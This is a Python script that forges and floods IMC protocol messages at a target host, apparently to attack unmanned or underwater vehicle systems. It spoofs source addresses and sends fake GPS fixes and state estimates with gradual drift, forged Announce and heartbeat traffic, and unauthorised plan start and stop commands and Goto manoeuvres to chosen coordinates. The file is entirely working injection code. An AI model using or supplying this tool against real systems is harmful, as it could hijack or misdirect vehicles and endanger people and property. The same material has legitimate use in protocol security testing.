#!/usr/bin/env python3

import argparse
import random
import sys
import time

import imc


def parse_target(target_str):
    host, port = target_str.rsplit(":", 1)
    return host, int(port)


def parse_addr(addr_str):
    return int(addr_str, 0)


def send_loop(args, build_fn):
    host, port = parse_target(args.target)
    src = parse_addr(args.src)
    dst = parse_addr(args.dst) if args.dst else 0xFFFF
    interval = 1.0 / args.rate
    count = args.count
    sent = 0

    while count == 0 or sent < count:
        mgid, payload = build_fn(sent)
        pkt = imc.packet(mgid, payload, src, dst, src_ent=args.src_ent)
        imc.send(pkt, host, port)
        sent += 1
        if count != 0 and sent >= count:
            break
        jitter = random.uniform(-args.jitter, args.jitter) / 1000.0 if args.jitter else 0
        time.sleep(max(0, interval + jitter))

    print(f"Sent {sent} packets to {host}:{port}")


def cmd_heartbeat(args):
    def build(i):
        return imc.MGID["Heartbeat"], imc.heartbeat()
    send_loop(args, build)


def cmd_gpsfix(args):
    lat = imc.deg2rad(args.lat)
    lon = imc.deg2rad(args.lon)
    drift = imc.deg2rad(args.drift_rate) if args.drift_rate else 0
    interval = 1.0 / args.rate

    def build(i):
        current_lat = lat + drift * interval * i
        current_lon = lon
        return imc.MGID["GpsFix"], imc.gps_fix(
            lat=current_lat, lon=current_lon,
            height=args.height, satellites=args.satellites,
        )
    send_loop(args, build)


def cmd_estate(args):
    lat = imc.deg2rad(args.lat)
    lon = imc.deg2rad(args.lon)
    drift = imc.deg2rad(args.drift_rate) if args.drift_rate else 0
    interval = 1.0 / args.rate

    def build(i):
        current_lat = lat + drift * interval * i
        return imc.MGID["EstimatedState"], imc.estimated_state(
            lat=current_lat, lon=imc.deg2rad(args.lon),
            depth=args.depth, alt=args.alt,
            psi=imc.deg2rad(args.heading),
            u=args.speed,
        )
    send_loop(args, build)


def cmd_plancontrol(args):
    op_map = {"start": 0, "stop": 1, "get": 2}
    op = op_map[args.op]

    def build(i):
        return imc.MGID["PlanControl"], imc.plan_control(
            op=op, plan_id=args.plan_id, type_val=0, request_id=i % 65536,
        )
    send_loop(args, build)


def cmd_goto(args):
    def build(i):
        return imc.MGID["Goto"], imc.goto_maneuver(
            lat=imc.deg2rad(args.lat), lon=imc.deg2rad(args.lon),
            z=args.depth, speed=args.speed, timeout=args.timeout,
        )
    send_loop(args, build)


def cmd_announce(args):
    def build(i):
        return imc.MGID["Announce"], imc.announce(
            sys_name=args.name, sys_type=args.sys_type,
            lat=imc.deg2rad(args.lat), lon=imc.deg2rad(args.lon),
            services=args.services,
        )
    send_loop(args, build)


def main():
    parser = argparse.ArgumentParser(description="Inject crafted IMC messages")
    parser.add_argument("--target", required=True, help="HOST:PORT (e.g., 10.10.10.10:6002)")
    parser.add_argument("--src", required=True, help="Source IMC address (e.g., 0x00D1)")
    parser.add_argument("--dst", default=None, help="Destination IMC address (default: 0xFFFF)")
    parser.add_argument("--src-ent", type=int, default=0xFF, help="Source entity ID (default: 255)")
    parser.add_argument("--rate", type=float, default=1.0, help="Packets per second (default: 1)")
    parser.add_argument("--count", type=int, default=0, help="Number of packets (0 = infinite)")
    parser.add_argument("--jitter", type=float, default=0, help="Timing jitter in ms")

    sub = parser.add_subparsers(dest="command", required=True)

    sub.add_parser("heartbeat")

    p = sub.add_parser("gpsfix")
    p.add_argument("--lat", type=float, required=True, help="Latitude in degrees")
    p.add_argument("--lon", type=float, required=True, help="Longitude in degrees")
    p.add_argument("--height", type=float, default=0, help="Height in meters")
    p.add_argument("--satellites", type=int, default=12)
    p.add_argument("--drift-rate", type=float, default=0, help="Lat drift in deg/s")

    p = sub.add_parser("estate")
    p.add_argument("--lat", type=float, required=True, help="Latitude in degrees")
    p.add_argument("--lon", type=float, required=True, help="Longitude in degrees")
    p.add_argument("--depth", type=float, default=0)
    p.add_argument("--alt", type=float, default=-1)
    p.add_argument("--heading", type=float, default=0, help="Heading in degrees")
    p.add_argument("--speed", type=float, default=0)
    p.add_argument("--drift-rate", type=float, default=0, help="Lat drift in deg/s")

    p = sub.add_parser("plancontrol")
    p.add_argument("--op", choices=["start", "stop", "get"], required=True)
    p.add_argument("--plan-id", default="")

    p = sub.add_parser("goto")
    p.add_argument("--lat", type=float, required=True)
    p.add_argument("--lon", type=float, required=True)
    p.add_argument("--depth", type=float, default=0)
    p.add_argument("--speed", type=float, default=1.5)
    p.add_argument("--timeout", type=int, default=60)

    p = sub.add_parser("announce")
    p.add_argument("--name", required=True)
    p.add_argument("--sys-type", type=int, default=1)
    p.add_argument("--lat", type=float, default=0)
    p.add_argument("--lon", type=float, default=0)
    p.add_argument("--services", default="")

    args = parser.parse_args()
    commands = {
        "heartbeat": cmd_heartbeat,
        "gpsfix": cmd_gpsfix,
        "estate": cmd_estate,
        "plancontrol": cmd_plancontrol,
        "goto": cmd_goto,
        "announce": cmd_announce,
    }
    try:
        commands[args.command](args)
    except KeyboardInterrupt:
        print()


if __name__ == "__main__":
    main()
